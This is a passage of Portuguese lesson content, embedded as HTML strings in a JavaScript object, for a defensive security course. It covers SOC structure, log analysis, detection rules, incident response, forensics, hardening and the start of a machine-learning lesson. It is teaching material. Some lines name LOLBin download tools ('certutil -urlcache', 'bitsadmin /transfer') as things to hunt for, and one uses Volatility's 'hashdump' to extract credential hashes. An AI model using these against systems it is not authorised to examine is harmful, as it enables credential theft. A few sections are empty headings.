<li>Persistência e cobertura se provam com marcadores inofensivos, sem apagar evidência de cliente.</li>
<li>Exfiltração em pentest ético se demonstra com arquivo sintético, nunca com dado real.</li>
<li>Relatório profissional prioriza risco de negócio, reprodução, remediação com dono e prazo.</li>
<li>Bug bounty é carreira legítima quando restrito ao escopo escrito do programa.</li>
</ul>`,
'bt-1': `<p><strong>Nesta aula, você vai aprender os fundamentos da defesa profissional: o que é e como se organiza um SOC em tiers, a defesa em profundidade em sete camadas, o arsenal Blue Team (SIEM, EDR, NIDS, SOAR e threat intelligence), como a Cyber Kill Chain defensiva quebra ataques em qualquer fase e como medir cobertura com MITRE ATT&amp;CK.</strong></p>
<h2>O que é um SOC?</h2>

<h2>Térs do SOC: quem faz o quê</h2>
<pre># Estrutura clássica de um SOC 24/7:
# Tier 1 - Triagem: recebe o alerta, filtra falso positivo, enriquece contexto
# Tier 2 - Investigação: análise profunda, contenção (isolar host, bloquear conta)
# Tier 3 - Resposta/hunt: forense, caça proativa, inteligência de ameaças
# Tier 4+ - Engenharia de detecção e TI: melhora regras, automatiza (SOAR)

# Analogia hospitalar:
# Tier 1 = recepcionista que mede sinais vitais
# Tier 2 = médico de emergência que estabiliza
# Tier 3 = especialista que investiga a causa raiz</pre>
<h2>Defense in depth: sete camadas que se compensam</h2>
<p>Defesa em profundidade assume que <strong>nenhum controle é perfeito</strong>; por isso empilhamos camadas independentes. Se o e-mail passar pelo gateway, o EDR pega a execução; se o EDR falhar, a segmentação limita o alcance; se tudo falhar, o backup imutável permite recuperar. É a tradução de “não coloque todos os ovos na mesma cesta” para arquitetura. Cada camada tem dono, métrica e teste periódico — controle não testado é decoração.</p>
<ol>
<li><strong>Física:</strong> crachás, biometria, controle de visitantes, trilhas de acesso.</li>
<li><strong>Rede:</strong> firewall, IDS/IPS, segmentação, DNS filtro.</li>
<li><strong>Endpoint:</strong> EDR, antivírus moderno, hardening, criptografia de disco.</li>
<li><strong>Aplicação:</strong> WAF, secure coding, validação de entrada, gestão de vulnerabilidades.</li>
<li><strong>Dados:</strong> criptografia em repouso e trânsito, DLP, backup 3-2-1-1-0.</li>
<li><strong>Identidade:</strong> MFA, PAM, menor privilégio, revisões de acesso trimestrais.</li>
<li><strong>Processo:</strong> políticas claras, treinamento, planos de resposta ensaiados.</li>
</ol>
<h2>O arsenal Blue Team</h2>
<p>O <strong>SIEM</strong> (Splunk, Elastic, Wazuh, Sentinel) centraliza logs de tudo, correlaciona eventos e dispara alertas — é o sistema nervoso do SOC. O <strong>EDR</strong> (CrowdStrike, Defender for Endpoint, Velociraptor) observa comportamento no endpoint: processo pai, linha de comando, injeção, persistência. O <strong>NIDS</strong> (Zeek, Suricata) lê o tráfego de rede. O <strong>SOAR</strong> automatiza playbooks (isolar host, desabilitar conta). A <strong>threat intelligence</strong> (MISP, VirusTotal, AlienVault OTX) contextualiza indicadores de comprometimento: este IP já foi C2? Este hash já foi ransomware?</p>
<pre># Todos os sensores, um destino: o SIEM (Wazuh/Elastic como exemplo lab):
# Linux:  /var/log/auth.log, auditd, journalctl
# Windows: Security/ System / PowerShell Operational (4624, 4625, 4688, 7045)
# Rede:   firewall deny/allow, Zeek conn.log, Suricata eve.json
# Cloud:  CloudTrail (AWS), Activity Log (Azure), GCP Audit Logs
# EDR:    processo, linha de comando, arquivos tocados, conexões

# Consulta de triagem rápida no SIEM (filtro conceitual):
# índice=endpoint | search process_name="powershell.exe" AND commandline="*enc*"
# Resultado esperado: lista de hosts + usuários para investigação Tier 2</pre>
<h2>Cyber Kill Chain defensiva: quebrar a cadeia em qualquer elo</h2>
<p>A Kill Chain do atacante é o mapa do defensor: <strong>Reconhecimento → Weaponização → Entrega → Exploração → Instalação → C2 → Ação sobre o objetivo</strong>. Em cada fase existe um controle que pode interromper tudo. Bloquear o anexo no gateway corta a entrega; bloquear macro corta a exploração; EDR corta a instalação; bloquear o C2 corta comando e exfiltração; segmentação corta o movimento lateral pós-C2. O defensor não precisa vencer todas as batalhas — precisa vencer <strong>uma</strong> delas antes do objetivo final.</p>
<pre># Mapeando controles por fase (exercício de mesa do Blue Team):
# Recon:      monitoramento de DNS/passivo; detectar enumeração externa (nmap)
# Entrega:    gateway de e-mail, sandbox de anexo, filtro de URL
# Exploit:    patch, EDR, bloqueio de macro e de script interpreter estranho
# Instalação: EDR comportamental, allowlist de aplicação
# C2:         proxy com allowlist, DNS sinkhole, alerta de beacon periódico
# Ação:       DLP na exfiltração, backup imutável, segmentação de banco
#
# Pergunta de ouro: "em qual fase mais barata eu quebro ESTE ataque?"</pre>
<h2>MITRE ATT&amp;CK para defensores: medir cobertura</h2>
<p>Cada técnica de ataque tem um ID no MITRE ATT&amp;CK (T1566 Phishing, T1059.001 PowerShell, T1003.001 LSASS). O Blue Team mapeia suas <strong>fontes de telemetria e regras de detecção</strong> contra cada técnica e calcula a cobertura: das técnicas relevantes ao meu ambiente, quantas eu detecto? Isso transforma discussão abstrata (“estamos seguros?”) em número auditável (“detectamos 38 de 62 técnicas aplicáveis; as cegas são X e Y”). O ATT&amp;CK Navigator permite visualizar esse mapa e priorizar o próximo sprint de detecção.</p>
<div class="tip">💡 Blue Team concentra a maior parte dos empregos em segurança. Red Team é glamouroso, mas a empresa contrata quem detecta, contém e responde às 3h da manhã.</div>
<div class="tip">⚠ Alerta sem contexto vira ruído e ruído vira cegueira. Toda regra nova deve responder: quem é o usuário, o que este host faz normalmente e qual preço de falso positivo estou disposto a pagar?</div>
<h2>Exercício proposto</h2>
<ol>
<li>Desenhe a arquitetura de defesa em profundidade de uma empresa fictícia com um controle concreto por camada e seu dono.</li>
<li>Escolha 10 técnicas MITRE ATT&amp;CK relevantes e monte uma tabela de cobertura com telemetria, regra e status.</li>
<li>Para um cenário de phishing com macro, identifique em qual fase da Kill Chain cada controle do seu ambiente atuaria.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>SOC é gente, processo e tecnologia operando em tiers: triagem, investigação, hunt e engenharia.</li>
<li>Defesa em profundidade empilha camadas independentes para que uma falha não vire desastre.</li>
<li>SIEM centraliza, EDR observa endpoint, NIDS lê rede, SOAR automatiza e TI contextualiza.</li>
<li>A Kill Chain defensiva permite quebrar o ataque em qualquer fase, na mais barata possível.</li>
<li>MITRE ATT&amp;CK transforma cobertura de detecção em métrica auditável por técnica.</li>
</ul>`,
'bt-2': `<p><strong>Nesta aula, você vai aprender a trabalhar com logs de verdade: onde estão as minas de ouro em Linux, Windows, web e firewall, os eventos que todo analista decora, como escrever e ajustar regras de detecção em SIEM e Suricata, o fluxo de triagem Tier 1 e a prática de threat hunting proativo.</strong></p>
<h2>Logs: a matéria-prima da verdade</h2>
<p>Log é o diário que a máquina escreveu sem saber que seria interrogada. Sem log, investigação é adivinhação; com log certo, um incidente se reconstitui em minutos. A primeira habilidade do analista é saber <strong>onde olhar</strong>: autenticação em Linux e Windows, processos criados, serviços instalados, acessos web e decisões de firewall. A segunda é entender que log sem horário sincronizado (NTP) e sem fuso consistente vira ficção — alinhe relógios antes de correlacionar qualquer coisa.</p>
<pre># Linux: onde o ouro mora
grep -E "Failed|Accepted" /var/log/auth.log | tail -n 50
# Failed password / Accepted publickey: força bruta e logins reais

journalctl -u ssh --since "1 hour ago" --no-pager
sudo grep -r "sudo" /var/log/auth.log | tail -n 30

# Windows (PowerShell no lab):
Get-WinEvent -LogName Security -MaxEvents 50 |
  Where-Object { $_.Id -in 4624,4625,4688,7045 } |
  Select-Object TimeCreated, Id, Message
# 4624 logon OK | 4625 falha | 4688 novo processo | 7045 serviço novo</pre>
<pre># Web e rede: padrões de ataque em texto puro
grep -E "404|403|500" /var/log/nginx/access.log | tail -n 100
awk '{print $1, $7}' /var/log/nginx/access.log | sort | uniq -c | sort -nr | head

# Zeek (conn.log) e firewall para enxergar fluxo:
# conns id.resp_p != 443 com bytes grandes de saída = possível exfiltração
cat conn.log | head
# campos: ts, uid, id.orig_h, id.resp_h, id.resp_p, orig_bytes, resp_bytes</pre>
<h2>Eventos que todo analista decora</h2>
<ul>
<li><strong>4625 em massa</strong> (Windows): muitas falhas de logon — força bruta ou senha vencida em serviço.</li>
<li><strong>4720 conta criada</strong>: usuário novo fora do processo de RH pode ser backdoor.</li>
<li><strong>Logon tipo 10 (RDP) de país estranho</strong>: conta privilegiada viajando sem o dono saber?</li>
<li><strong>Word/Excel gerando powershell</strong>: macro maliciosa (T1204) — nunca é inocente por padrão.</li>
<li><strong>powershell -enc</strong> (base64): ofuscação clássica de comando.</li>
<li><strong>sudo su / chmod 777</strong> fora de horário: abuso de privilégio em investigação.</li>
<li><strong>Nova regra de firewall</strong>: mudança não autorizada ou persistência de rede.</li>
</ul>
<pre># Linux rápido: quem entrou, como e quando
last -F | head -n 20
who -a
grep "Accepted" /var/log/auth.log | awk '{print $(NF-3), $(NF-1)}' | sort | uniq -c

# Windows: linhas de comando de processos (4688 exige auditoria ativada)
# Procure por: rundll32, regsvr32, mshta, certutil -urlcache, bitsadmin /transfer
# Interpretação: binário legítimo com função errada = LOLBin em uso malicioso</pre>
<h2>Regras de detecção: escrever, testar, ajustar</h2>

<pre># Splunk (SPL) — analogia em qualquer SIEM (KQL, Lucene, Sigma):
index=windows EventCode=4625 sourcetype=WinEventLog:Security
| stats count as falhas by user, src_ip
| where falhas &gt;= 5
| sort - falhas

# O padrão que importa: força bruta QUE FUNCIONOU
index=windows (EventCode=4625 OR EventCode=4624)
| transaction user maxspan=10m
| where failed &gt;= 3 AND success = 1
| table _time, user, src_ip, dest_host</pre>
<pre># Suricata (NIDS) — assinatura de laboratório para varredura SYN:
alert tcp any any -&gt; any any (msg:"POSSIVEL TCP SYN SCAN";
  flags:S; threshold:type both,track by_src,count 20,seconds 10;
  sid:1000001; rev:1;)

# Wazuh/Elastic (filtro conceitual de hunt):
# rule.description:"powershell encoded command" AND agent.name:"WS-042"
# Ação: anexar usuário, host, processo pai e comando ao ticket Tier 2</pre>
<h2>Triagem Tier 1: o fluxo que salva a noite</h2>
<ol>
<li><strong>É verdade?</strong> Confira contexto: usuário real, horário comercial, host crítico, mudança recente.</li>
<li><strong>É falso positivo?</strong> Documente a causa e ajuste a regra — melhorar o SIEM faz parte do trabalho.</li>
<li><strong>É verdadeiro?</strong> Contenha já: isole o host na VLAN de quarentena, desabilite a conta, bloqueie o IP.</li>
<li><strong>Escalone com pacote completo:</strong> o quê, quando, evidências, ação tomada e próxima hipótese.</li>
</ol>
<p>Analogia de plantão médico: febre pode ser gripe ou sepse; o Tier 1 mede temperatura, pressão e histórico antes de decidir entre “casa e dipirona” ou “UTI”. Triagem ruim não é falta de inteligência — é falta de contexto no alerta. Por isso analistas seniores enriquecem alertas com dono do ativo, criticidade, viagens recentes e mudanças agendadas.</p>
<div class="tip">💡 Detecção boa não é mais regras, é melhor contexto. Alerta que não responde quem é o usuário e o que o host faz normalmente vai virar ruído — e ruído vira ataque perdido.</div>
<h2>Threat hunting: não esperar o sininho tocar</h2>
<p>Hunting é investigação proativa guiada por hipótese: em vez de reagir ao alerta, você procura o que o adversário faria e o sensor talvez não tenha gritado. Exemplos clássicos: <strong>beaconing</strong> a intervalos regulares para fora (analise NetFlow/Zeek), processo com nome estranho num servidor de banco que nunca teve desktop, ou DNS com volume muito acima da baseline. Times maduros reservam um bloco semanal (“hunt day”) só para caçar — sem isso, a agenda é sequestrada pelas urgências alheias.</p>
<pre># Hipóteses de hunt com comandos de bancada (lab):
# 1) Beaconing: intervalos regulares para o mesmo destino (Zeek/NetFlow)</pre>
<div class="tip">⚠ Desligar máquina suspeita antes de coletar memória pode apagar a prova. Isole pela rede, preserve RAM quando o caso exigir, e escale com o pacote pronto.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Numa VM Windows de laboratório, gere falhas e sucessos de logon e localize os eventos 4625 e 4624 com comando e horário.</li>
<li>Escreva uma regra de “5 falhas + 1 sucesso em 10 minutos” em pseudo-SPL/Sigma e explique cada campo do alerta ideal.</li>
<li>Formule três hipóteses de hunt para um servidor de banco de dados e indique a telemetria que você consultaria em cada uma.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Logs de autenticação, processos, web, firewall e EDR são a matéria-prima de qualquer investigação.</li>
<li>4625 em massa, 4720, RDP estranho e Word chamando PowerShell são sinais para decorar.</li>
<li>Regra boa tem contexto, limiar testado e ação clara; falso positivo documentado também é produto.</li>
<li>Triagem Tier 1 confirma, contém e escala com pacote completo de evidências.</li>
<li>Threat hunting troca reação por hipótese: beaconing, DNS anômalo e processos fora da baseline.</li>
</ul>`,
'bt-3': `<p><strong>Nesta aula, você vai aprender resposta a incidentes e forense com método NIST: as seis fases, a contenção imediata de ransomware sem desligar a máquina, a cadeia de custódia que torna a evidência válida, ferramentas de disco, memória, rede e timeline, e o post-mortem blameless que transforma crise em melhoria.</strong></p>
<h2>NIST: as seis fases da resposta</h2>
<p>Incidente não se improvisa; se ensaia. O ciclo do NIST organiza a resposta em <strong>Preparação, Detecção e Análise, Contenção, Erradicação, Recuperação e Lições Aprendidas</strong>. A fase mais importante é a primeira e acontece antes do problema: playbooks escritos, contatos atualizados, ferramentas instaladas, acessos de emergência testados e um exercício de mesa (tabletop) com diretoria, jurídico e comunicação. Analogia de brigada de incêndio: ninguém aprende onde fica o extintor durante o incêndio.</p>
<ol>
<li><strong>Preparação:</strong> playbooks, inventário, backups testados, kit forense, árvore de escalação.</li>
<li><strong>Detecção e análise:</strong> é incidente mesmo? qual o escopo, quais hosts e contas?</li>
<li><strong>Contenção:</strong> estancar a sangria — isolar, bloquear, desabilitar — sem apagar evidência.</li>
<li><strong>Erradicação:</strong> remover a causa: malware, conta persistente, vulnerabilidade.</li>
<li><strong>Recuperação:</strong> voltar a operar com segurança verificada e monitoramento reforçado.</li>
<li><strong>Lições aprendidas:</strong> post-mortem sem culpa, cada aprendizado vira ticket com dono e prazo.</li>
</ol>
<h2>Ransomware: o incidente que não espera</h2>

<pre># Contenção em laboratório/simulado (conceito operacional):
# 1) Mover host para VLAN de quarentena no switch/firewall (não desligar)
# 2) No AD: desabilitar conta suspeita, revogar sessões, forçar troca de senha
#    Disable-ADAccount -Identity usuario.suspeito
#    Revoke-ADKerberosTickets? (sessões Kerberos) conforme ambiente

# 3) Coletar memória ANTES de erradicar (Volatility-ready):
#    Windows: DumpIt / FTK Imager capturando RAM + disco com hash SHA256

# 4) Bloquear IOCs coletados no proxy/firewall e testar o backup offline
#    Nunca restaurar backup sem saber a data do primeiro comprometimento</pre>
<h2>Cadeia de custódia: evidência que vale em tribunal</h2>
<p>Forense sem cadeia de custódia é anedota. O ritual é simples e inegociável: documentar <strong>quem coletou, quando, como e com qual ferramenta</strong>; gerar hash SHA256 da imagem o mais rápido possível; trabalhar sempre sobre cópia, nunca no artefato original; registrar cada acesso posterior; usar lacres e mídias protegidas quando o caso for judicial. Se um elo quebra, a defesa questiona a evidência inteira — e tem razão.</p>
<pre># Disco: imagem bit a bit + hash (FTK Imager / dd em lab):
dd if=/dev/sdb of=imagem-lab.img bs=4M status=progress
sha256sum imagem-lab.img &gt; imagem-lab.img.sha256

# Verificação antes de analisar:
sha256sum -c imagem-lab.img.sha256
# OK = artefato íntegro; trabalhe na cópia montada somente leitura

# Registro mínimo de custódia (planilha):
# data/hora | artefato | coletado por | método | hash SHA256 | acessos</pre>
<h2>Ferramentas por camada de evidência</h2>
<ul>
<li><strong>Disco:</strong> FTK Imager para coleta, Autopsy/Sleuth Kit para análise.</li>
<li><strong>Memória:</strong> Volatility 3 — processos, conexões, injeções, cmdline.</li>
<li><strong>Rede:</strong> Zeek logs para metadados, Wireshark para PCAP detalhado.</li>
<li><strong>Timeline:</strong> Plaso/log2timeline para ordenar eventos de múltiplas fontes.</li>
<li><strong>Windows:</strong> ferramentas de Eric Zimmerman — EVTX, MFT, shellbags, prefetch, Amcache, LNK.</li>
</ul>
<pre># Volatility 3 (análise de memória em imagem de lab):
volatility3 -f memdump.raw windows.pslist
# lista processos: PID, PPID, nome, horário de criação

volatility3 -f memdump.raw windows.netscan
# conexões ativas/passadas: IP remoto, porta, estado, dono

volatility3 -f memdump.raw windows.cmdline
# linha de comando completa — o ouro do endpoint

volatility3 -f memdump.raw windows.malfind
# regiões de memória executáveis suspeitas (injeção de código)

volatility3 -f memdump.raw windows.hashdump
# hashes para correlação com VirusTotal (apenas em lab/autorizado)</pre>
<h2>Timeline e artefatos Windows que contam a história</h2>
<p>Um incidente vira narrativa quando você ordena: primeiro acesso, execução, persistência, movimento lateral, exfiltração, detecção. No Windows, <strong>Prefetch</strong> mostra o que rodou e quando; <strong>Amcache</strong> registra executáveis vistos; <strong>SRUM</strong> mede uso de rede por processo; <strong>shellbags</strong> revelam pastas acessadas; arquivos <strong>LNK</strong> e jump lists contam atalhos abertos. No Linux, <code>journalctl</code>, <code>auth.log</code> e <code>auditd</code> fazem o papel. A timeline do Plaso costura fontes distintas numa única ordem cronológica auditável.</p>
<pre># Linha do tempo rápida em lab Linux:
journalctl --since "2026-01-10 08:00" --until "2026-01-10 12:00" --no-pager
last -F; who -a
# Plaso (conceito): log2timeline.py + psort.py geram timeline ordenada</pre>
<h2>Post-mortem que funciona: blameless e mensurável</h2>
<p>Post-mortem sério reconstrói a timeline completa (primeiro acesso → detecção → contenção → resolução), mede <strong>MTTD</strong> e <strong>MTTR</strong>, separa causa raiz de sintomas e gera ações com dono e prazo. Sem culpa: quem esconde erro por medo repete o incidente. Registre também o que funcionou.</p>
<div class="tip">💡 A pergunta certa em todo incidente não é “quem errou?”, e sim “como nosso sistema permitiu que isso fosse tão rápido, lento ou invisível?”. Processo falhou; pessoa aprendeu.</div>
<div class="tip">⚠ Restaurar de backup ou simplesmente reinstalar sem entender a porta de entrada é convidar o atacante a voltar pela mesma janela. Erradicação significa fechar a causa, não só apagar o sintoma.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Escreva um playbook de uma página para ransomware cobrindo isolamento, contas, IOCs, backups e comunicação com diretoria.</li>
<li>Numa imagem de memória de laboratório, rode pslist, netscan e cmdline do Volatility e monte a primeira página da timeline.</li>
<li>Simule um post-mortem blameless de um incidente fictício com MTTD, MTTR e três ações com dono e prazo.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>NIST organiza a resposta em preparação, detecção, contenção, erradicação, recuperação e lições.</li>
<li>Ransomware se contém isolando sem desligar, desabilitando contas e verificando backups antes de decidir.</li>
<li>Cadeia de custódia com hash SHA256 torna a evidência defensável juridicamente.</li>
<li>Volatility, Zeek, Wireshark e Plaso extraem memória, rede e timeline de múltiplas fontes.</li>
<li>Post-mortem blameless mede MTTD/MTTR e converte aprendizado em tickets com dono e prazo.</li>
</ul>`,
'bt-4': `<p><strong>Nesta aula, você vai aprender o trabalho chato que evita o desastre: hardening Linux e Windows baseado em CIS Benchmarks, identidade como novo perímetro com MFA resistente a phishing e PAM, os princípios do Zero Trust na prática, monitoramento de conformidade e a regra de backup 3-2-1-1-0 com restore testado.</strong></p>
<h2>Hardening: a base chata que salva o SOC</h2>

<pre># Linux hardening essencial (VM de laboratório):
# SSH: somente chave, sem root, sem senha
# /etc/ssh/sshd_config:
#   PermitRootLogin no
#   PasswordAuthentication no
#   PubkeyAuthentication yes
#   Port 2222 (opcional; obscuridade NÃO substitui chave forte)

sudo systemctl disable cups bluetooth 2&gt;/dev/null; true
sudo apt install -y unattended-upgrades fail2ban auditd lynis

# Firewall default-deny, liberando só o publicado:
ufw default deny incoming
ufw default allow outgoing
ufw allow 22/tcp comment "SSH chave"
ufw enable
sudo lynis audit system --quick</pre>
<pre># Windows hardening prioritário:
# - LAPS: senha local de admin única por máquina, rotacionada
# - PowerShell: logging de ScriptBlock (4104) + Constrained Language onde viável
# - Defender Application Control / AppLocker em servidores sensíveis
# - Desabilitar SMBv1, WDigest (onde aplicável), NTLM legado progressivamente
# - BitLocker em endpoints; Secure Boot e TPM quando disponíveis

# Verificação rápida de exposição SMB (lab):
nmap --script smb-protocols -p 445 192.168.56.70
# Resultado ideal: apenas SMB 2.0.2+ / 3.x, nunca 1.0</pre>
<h2>Identidade: o novo perímetro</h2>

<pre># Política mínima de identidade (checklist de auditoria):
# [ ] MFA FIDO2/passkey em VPN, O365/Google, AWS/Azure/GCP consoles
# [ ] Contas privilegiadas separadas das contas diárias de e-mail
# [ ] PAM com checkout temporário e gravação de sessão
# [ ] Sem admin local nas estações; LAPS em cada endpoint
# [ ] Revisão trimestral de grupos (access review) com dono do recurso

# ⚠ Nunca: admin de domínio lendo e-mail no mesmo perfil.
# Um clique no phishing derruba o reino inteiro.</pre>
<h2>Mínimo privilégio na prática</h2>
<p>Menor privilégio não é frase de slide; é pergunta diária: <em>este usuário, este serviço e este token precisam exatamente disto, só neste recurso e só por este tempo?</em> Usuários comuns não devem ter admin local. Contas de serviço ganham senhas longas, gerenciadas e rotacionadas — nunca reutilizadas em vários servidores. Grupos privilegiados passam por revisão trimestral: quem entrou, quem saiu, quem pode aprovar o próximo. Acesso ocioso é estoque de risco que ninguém conta.</p>
<pre># Auditoria básica de privilégio (lab AD):
# PowerShell (AD):
Get-ADGroupMember -Identity "Domain Admins" | Select-Object Name, SamAccountName
Get-ADUser -Filter * -Properties PasswordLastSet |
  Sort-Object PasswordLastSet | Select-Object -First 20 Name,PasswordLastSet
# Senhas de serviço antigas e grupos inchados = achado de auditoria imediato

# Linux: revisar sudoers antes de conceder
grep -v "^#" /etc/sudoers.d/* 2&gt;/dev/null
sudo -l -U usuario-teste</pre>
<h2>Zero Trust: nunca confie, sempre verifique</h2>
<p>Zero Trust parte de uma premissa desconfortável: <strong>assume-se a brecha</strong> — o atacante pode já estar dentro. Daí decorrem quatro princípios: verificar cada requisição (usuário, dispositivo, contexto), não confiar na rede interna como zona segura, aplicar menor privilégio com blast radius pequeno e coletar telemetria para decidir em tempo real. Na prática isso vira <strong>microsegmentação</strong> (aplicação, banco e arquivos em zonas separadas), acesso condicional (dispositivo gerenciado + local esperado + MFA) e mTLS entre serviços.</p>
<pre># Desenho conceitual de microsegmentação:
# Internet -&gt; WAF/ALB -&gt; App (sem acesso direto ao banco fora da regra)
# App -&gt; Banco:5432 apenas do grupo da aplicação
# Admin -&gt; via bastion/PAM com MFA; nunca SSH aberto da internet
# Politica: dispositivo gerenciado + MFA + risco baixo, senao negar e logar</pre>
<h2>Conformidade: CIS, OpenSCAP, Lynis e auditorias</h2>
<p>Benchmark sem verificação contínua vira intenção. <strong>Lynis</strong> e <strong>OpenSCAP</strong> convertem CIS em evidência para ISO 27001, SOC 2 e auditorias; os <strong>CIS Controls</strong> priorizam inventário, vulnerabilidades, backups e resposta. Trate não-conformidade como dívida com dono, risco aceito ou prazo.</p>
<pre># Auditoria automatizada em lab:
lynis audit system --quick
# OpenSCAP: aplicar perfil CIS Level 1 em imagem de teste e guardar o relatorio XML</pre>
<h2>Backup: o controle final contra ransomware</h2>
<p>A regra é <strong>3-2-1-1-0</strong>: três cópias, duas mídias, uma offsite, uma imutável/offline e zero erros no teste. Backup que o atacante pode apagar na mesma credencial é refém, não reserva. Restore drill trimestral cronometrado é obrigatório: backup não testado é backup que não existe.</p>
<pre># Teste de restauração documentado (exemplo de rotina):
# 1) Restaurar VM crítica para rede isolada (nunca direto em produção)
# 2) Verificar integridade: boot, serviços, amostra de dados, hashes
# 3) Cronometrar RTO real vs objetivo; registrar em planilha de drills
# 4) Falha = ticket P1 com causa raiz, não "tentar de novo mês que vem"

# Checklist 3-2-1-1-0:
# [ ] 3 cópias dos dados críticos  [ ] 2 tipos de mídia
# [ ] 1 cópia offsite              [ ] 1 imutável/offline (air gap)
# [ ] 0 erros no último restore drill</pre>
<div class="tip">💡 Se você lembrar de uma coisa só desta aula: MFA em tudo que for crítico + backup imutável testado. Esses dois controles, sozinhos, eliminam a maioria dos desastres que chegam ao noticiário.</div>
<div class="tip">⚠ Backup que nunca foi restaurado em teste é uma promessa, não uma garantia. Agende o restore drill trimestral antes do primeiro ransomware cobrar a lição.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Aplique o checklist de hardening SSH e firewall numa VM Linux sua e rode <code>lynis audit system --quick</code>.</li>
<li>Escreva uma política de identidade mínima com MFA FIDO2, PAM, LAPS e revisão trimestral de grupos.</li>
<li>Execute (ou simule) um restore drill completo e preencha o checklist 3-2-1-1-0 com RTO medido.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Hardening CIS reduz superfície: serviços mortos, SSH por chave, firewall default-deny, LAPS.</li>
<li>Identidade é o novo perímetro: FIDO2/passkey, PAM e separação entre conta admin e e-mail.</li>
<li>Zero Trust assume a brecha e verifica cada requisição com microsegmentação e telemetria.</li>
<li>Lynis e OpenSCAP convertem CIS em evidência auditável de conformidade.</li>
<li>Backup 3-2-1-1-0 só vale com uma cópia imutável e restore drill trimestral cronometrado.</li>
</ul>`,
'ia-1': `<p><strong>Nesta aula, você vai aprender como máquinas aprendem de verdade: a inversão entre regras escritas e exemplos, os três tipos de aprendizado, a anatomia de uma rede neural com pesos e ativações, o loop sagrado de treino com backpropagation e gradiente, o vilão overfitting e por que só agora a explosão aconteceu.</strong></p>
<h2>Machine Learning: trocar regras por exemplos</h2>

<pre># A inversão fundamental:
# Clássico:  dados + regras escritas  -&gt; respostas
# ML:        dados + respostas        -&gt; regras (o modelo)

# Exemplo concreto com scikit-learn (Python real):
from sklearn.linear_model import LinearRegression
X = [[30], [45], [60], [80]]      # idade do equipamento (anos de uso x10)
y = [120, 95, 70, 40]              # valor de revenda em milhares
modelo = LinearRegression().fit(X, y)
print(modelo.predict([[50]]))      # previsão para um caso novo</pre>
<h2>Os três tipos de aprendizado</h2>
<p><strong>Supervisionado</strong> aprende com rótulos: cada entrada vem acompanhada da resposta correta. Divide-se em <strong>regressão</strong> (prever um número: preço, temperatura, demanda) e <strong>classificação</strong> (prever uma categoria: spam/não spam, aprovado/reprovado). É o tipo mais usado em empresas porque o mundo corporativo vive de prever valores e categorias sobre dados históricos rotulados. <strong>Não supervisionado</strong> aprende sem gabarito: agrupa padrões semelhantes (segmentação de clientes, clustering) ou reduz dimensões para enxergar estrutura. <strong>Por reforço</strong> aprende por tentativa, erro e recompensa — de jogos e robótica ao RLHF que afina LLMs como o ChatGPT com feedback humano.</p>
<pre># Supervisionado vs não supervisionado em código:
from sklearn.ensemble import RandomForestClassifier
from sklearn.cluster import KMeans

# Classificação supervisionada (com rótulos y)
clf = RandomForestClassifier(random_state=42)
clf.fit(X_treino, y_treino)        # y = "comprou"/"nao comprou"
print(clf.predict(X_novo))

# Clustering não supervisionado (sem rótulos)
km = KMeans(n_clusters=3, n_init=10, random_state=42)
grupos = km.fit_predict(clientes)  # 3 perfis descobertos nos dados</pre>
<h2>Rede neural: pesos, camadas e o truque da não-linearidade</h2>

<pre># Neurônio mínimo em Python puro (intuição antes do framework):
import math
def relu(x):
    return max(0.0, x)

def neuronio(entradas, pesos, bias):
    soma = sum(e * p for e, p in zip(entradas, pesos)) + bias
    return relu(soma)

# entrada: [pixels, preco, idade]; pesos aprendidos no treino
print(neuronio([0.8, 0.2, 0.5], [1.4, -0.7, 0.3], -0.2))</pre>
<h2>O loop sagrado: forward, erro, backward, ajuste</h2>
<ol>
<li><strong>Forward:</strong> os dados atravessam a rede e produzem uma previsão.</li>
<li><strong>Erro (loss):</strong> comparamos previsão com realidade; a função de perda mede a distância.</li>
<li><strong>Backward:</strong> backpropagation calcula, via cálculo diferencial, quanto cada peso contribuiu para o erro.</li>
<li><strong>Gradient descent:</strong> ajusta cada peso na direção que reduz o erro, em passos pequenos (learning rate).</li>
<li><strong>Repita:</strong> milhões de vezes, com lotes diferentes de dados, até a perda estabilizar.</li>
</ol>
<p>Analogia de descida no escuro: imagine uma montanha coberta de neblina onde você só sente a inclinação sob os pés. Você dá um passo na direção descendente, sente de novo, ajusta. É exatamente o gradiente: a direção local de maior descida. Learning rate grande demais faz você saltar montanha adentro; pequeno demais, anda a vida inteira sem chegar. A matemática é escondida por PyTorch e TensorFlow — mas o loop é o mesmo em todos.</p>
<pre># Mini-loop de treino com scikit-learn MLP (estrutura real):
from sklearn.neural_network import MLPClassifier
from sklearn.model_selection import train_test_split

X_train, X_test, y_train, y_test = train_test_split(
    X, y, test_size=0.2, random_state=42)
rede = MLPClassifier(hidden_layer_sizes=(64, 32), max_iter=300)
rede.fit(X_train, y_train)         # forward/backward internos
print("acuracia no teste:", rede.score(X_test, y_test))</pre>
<h2>Overfitting: decorar a prova em vez de aprender a matéria</h2>
<p>Overfitting é o modelo que <strong>decora</strong> o treino e fracassa na vida real (99% no treino, 60% no teste): memorizou o gabarito sem aprender a matéria. Remédios: <strong>mais dados, modelo mais simples, regularização (L2, dropout), early stopping e validação cruzada</strong>. A nota que conta é a de dados nunca vistos.</p>
<pre># Diagnóstico rápido de overfitting:
from sklearn.metrics import accuracy_score
acc_treino = accuracy_score(y_train, rede.predict(X_train))
acc_teste = accuracy_score(y_test, rede.predict(X_test))
print(f"treino={acc_treino:.2f} teste={acc_teste:.2f}")
# treino muito maior que teste = overfitting provável
# Correções: mais dados, menos camadas, dropout, regularização</pre>
<h2>Por que explodiu só agora?</h2>
<ul>
<li><strong>Dados:</strong> a internet gerou bilhões de exemplos rotulados e não rotulados.</li>
<li><strong>GPUs:</strong> paralelismo massivo — o que levaria séculos em CPU treina em dias.</li>
<li><strong>Arquiteturas:</strong> Transformers (2017, “Attention is All You Need”) → GPT, BERT e tudo o que veio depois.</li>
<li><strong>Frameworks:</strong> PyTorch, TensorFlow e scikit-learn escondem a matemática pesada.</li>
</ul>
